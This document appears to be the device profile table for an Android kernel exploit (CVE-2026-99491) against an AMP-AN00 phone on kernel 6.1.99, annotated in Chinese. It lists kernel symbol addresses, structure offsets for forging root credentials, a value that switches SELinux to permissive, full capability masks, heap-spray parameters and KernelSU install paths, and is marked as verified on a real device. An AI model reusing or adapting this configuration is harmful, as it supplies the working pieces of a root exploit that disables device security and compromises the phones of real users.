| 字段 | 值 | 来源 |
|---|---|---|
| `format` | `1` | 常量 1（exp.c:692 要求） |
| `cve` | `CVE-2026-99491` | 常量 |
| `release` | `6.1.99-android14-11-g5859fbdbad8c` | 设备 uname -r（运行时 strcmp，exp.c:870） |
| `arch` | `arm64` | 设备 uname -m = aarch64 |
| `label` | `AMP-AN00 6.1.99-android14-11 (static-derived, device-verified 2026-11-29)` | 人工标注 |
| `verified` | `1` | 1（2026-11-29 实机验证通过，exec.mark = EXEC-OK，见 docs/09） |
| `page_size` | `4096` | 设备 sysconf(_SC_PAGESIZE) |
| `sym_uhid_worker` | `0xffffffc008e824c8` | kallsyms: uhid_device_add_worker |
| `sym_ihe_default` | `0xffffffc00877cddc` | 占位 = input_inject_event（6.1.99 无 input_handle_events_default） |
| `sym_inject_event` | `0xffffffc00877cddc` | kallsyms: input_inject_event |
| `sym_selinux_state` | `0xffffffc00a6d89d0` | kallsyms: selinux_state |
| `sym_init_cred` | `0xffffffc00a0b1500` | kallsyms: init_cred |
| `sym_per_cpu_offset` | `0xffffffc00a08b650` | kallsyms: __per_cpu_offset |
| `sym_runqueues` | `0xffffffc00a06f600` | kallsyms: runqueues |
| `sym_input_dev_list` | `0xffffffc00a4fa9b8` | kallsyms: input_dev_list |
| `cred_site_low21` | `1049568` | 反汇编: prepare_creds 内 bl kmem_cache_alloc 的地址 & 0x1fffff |
| `kcfi_handle_events` | `0` | 占位 0（6.1.99 无 handle_events，未使用） |
| `kcfi_handler_event` | `4149655939` | 反汇编: u32(input_inject_event-4) |
| `c_off_h` | `512` | 人工布局（input_buf 内） |
| `c_off_p` | `640` | 人工布局 |
| `c_off_d` | `768` | 人工布局（= c_off_p + sizeof(input_handler)） |
| `c_off_e` | `2400` | 人工布局 |
| `c_off_scratch` | `2560` | 人工布局 |
| `c_off_fake` | `3002` | 人工布局；3002 使 (0x56+3002)%8==0，fake cred 8 字节对齐（3000 未对齐会整机 panic，见 docs/09 §3） |
| `ts_off_cred` | `2104` | BTF: task_struct.cred |
| `ts_off_real_cred` | `2096` | BTF: task_struct.real_cred |
| `ts_off_comm` | `2120` | BTF: task_struct.comm |
| `rq_off_curr` | `2720` | BTF: rq.curr |
| `rq_off_idle` | `2728` | BTF: rq.idle |
| `uhid_input_buf_data_off` | `86` | BTF: uhid_device.input_buf + uhid_event.u.input2.data |
| `uhid_waitq_head_off` | `4492` | BTF: uhid_device.head |
| `uhid_outq_off` | `4496` | BTF: uhid_device.outq |
| `uhid_worker_off` | `9216` | BTF: uhid_device.worker |
| `uhid_worker_func_off` | `9240` | BTF: uhid_device.worker + work_struct.func |
| `uhid_serial_read_base_off` | `88` | BTF data_off + 2（hid_field_extract(raw_data+1, offset=8)） |
| `uhid_waitq_self` | `4472` | BTF: uhid_device.waitq + wait_queue_head.head |
| `input_dev_size` | `1608` | BTF: sizeof(input_dev) |
| `input_dev_evbit_off` | `40` | BTF: input_dev.evbit |
| `input_dev_swbit_off` | `200` | BTF: input_dev.swbit |
| `input_dev_grab_off` | `504` | BTF: input_dev.grab |
| `input_dev_event_lock_off` | `512` | BTF: input_dev.event_lock |
| `input_dev_num_vals_off` | `1520` | BTF: input_dev.num_vals |
| `input_dev_max_vals_off` | `1524` | BTF: input_dev.max_vals |
| `input_dev_vals_off` | `1528` | BTF: input_dev.vals |
| `input_dev_absbit_off` | `152` | BTF: input_dev.absbit |
| `input_dev_absinfo_off` | `344` | BTF: input_dev.absinfo |
| `input_dev_event_off` | `496` | BTF: input_dev.event |
| `input_dev_hlist_off` | `1488` | BTF: input_dev.h_list |
| `input_dev_inhibited_off` | `1568` | BTF: input_dev.inhibited |
| `input_dev_id_off` | `24` | BTF: input_dev.id |
| `input_dev_node_off` | `1504` | BTF: input_dev.node |
| `absinfo_size` | `24` | BTF: sizeof(input_absinfo) |
| `input_handle_size` | `80` | BTF: sizeof(input_handle) |
| `input_handle_dev_off` | `24` | BTF: input_handle.dev |
| `input_handle_handler_off` | `32` | BTF: input_handle.handler |
| `input_handle_events_off` | `40` | 占位 40（= d_node.next；grab 路径不遍历 d_node） |
| `input_handler_event_off` | `8` | BTF: input_handler.event |
| `cred_req` | `176` | BTF: sizeof(cred)（cred_jar object_size） |
| `cred_bytes` | `176` | BTF: sizeof(cred) |
| `cred_uid_off` | `4` | BTF: cred.uid |
| `cred_euid_off` | `20` | BTF: cred.euid |
| `cred_securebits_off` | `36` | BTF: cred.securebits |
| `cred_cap_permitted_off` | `48` | BTF: cred.cap_permitted |
| `cred_cap_effective_off` | `56` | BTF: cred.cap_effective |
| `cred_cap_bset_off` | `64` | BTF: cred.cap_bset |
| `cred_security_off` | `120` | BTF: cred.security |
| `cred_user_off` | `128` | BTF: cred.user |
| `cred_user_ns_off` | `136` | BTF: cred.user_ns |
| `cred_rcu_off` | `160` | BTF: cred 匿名 union.rcu |
| `cred_rcu_size` | `16` | BTF: sizeof(callback_head) |
| `selinux_enforcing_off` | `0` | BTF: selinux_state.enforcing |
| `selinux_initialized_off` | `2` | BTF: selinux_state.initialized |
| `selinux_restore_value` | `65536` | 反汇编/BTF: 1 << (8*initialized_off)（enforcing=0, initialized=1） |
| `selinux_shell_domain` | `u:r:shell:s0` | 设备 ps -Z（shell 域） |
| `cap_last_cap` | `40` | Image: cap_last_cap 变量值 |
| `cap_full_mask` | `2199023255551` | (1 << (cap_last_cap+1)) - 1 |
| `spray_pairs` | `24` | 沿用 6.12 profile（几何参数，非内核派生） |
| `spray_len` | `1664` | 沿用 6.12 profile（>= input_dev_size） |
| `spray_count` | `4096` | 沿用 6.12 profile |
| `spray_spread_ms` | `300` | 沿用 6.12 profile |
| `spray_burst_min` | `512` | 沿用 6.12 profile（需 reclaim-probe 校准） |
| `spray_burst_step` | `64` | 沿用 6.12 profile |
| `spray_wait_ms` | `0` | 沿用 6.12 profile |
| `spray_hold_wait_ms` | `10000` | 沿用 6.12 profile |
| `spray_fill` | `64` | 沿用 6.12 profile |
| `spray_trigger_rounds` | `4` | 沿用 6.12 profile |
| `spray_respray_rounds` | `3` | 沿用 6.12 profile |
| `spray_cpu` | `0` | 沿用 6.12 profile |
| `spray_skb_req` | `2048` | 沿用 6.12 profile（ALIGN(spray_len,64)+ALIGN(skb_shared_info,64)） |
| `pm_binder_lib` | `libbinder_ndk.so` | Android 通用 ABI（沿用 6.12 profile） |
| `pm_service` | `package` | Android 通用 ABI |
| `pm_interface` | `android.content.pm.IPackageManager` | Android 通用 ABI |
| `pm_txn_get_application_info` | `9` | Android 通用 ABI |
| `pm_txn_get_package_info` | `3` | Android 通用 ABI |
| `pm_user_id` | `0` | Android 通用 ABI |
| `ksu_manager` | `me.weishu.kernelsu` | KernelSU 默认 |
| `ksu_manager_apk_root` | `/data/app` | KernelSU 默认 |
| `ksu_workdir` | `/data/local/tmp/cve99491` | KernelSU 默认 |
| `ksu_module_name` | `kernelsu.ko` | KernelSU 默认 |
| `ksu_ksud_name` | `ksud` | KernelSU 默认 |
| `ksu_ksud_path` | `/data/adb/ksud` | KernelSU 默认 |
| `ksu_ksu_bin_dir` | `/data/adb/ksu/bin` | KernelSU 默认 |
| `ksu_modules_dir` | `/data/adb/modules` | KernelSU 默认 |
| `ksu_lib_subpath` | `lib/arm64/libksud.so` | KernelSU 默认 |
| `ksu_lib_subpath_v8a` | `lib/arm64-v8a/libksud.so` | KernelSU 默认 |
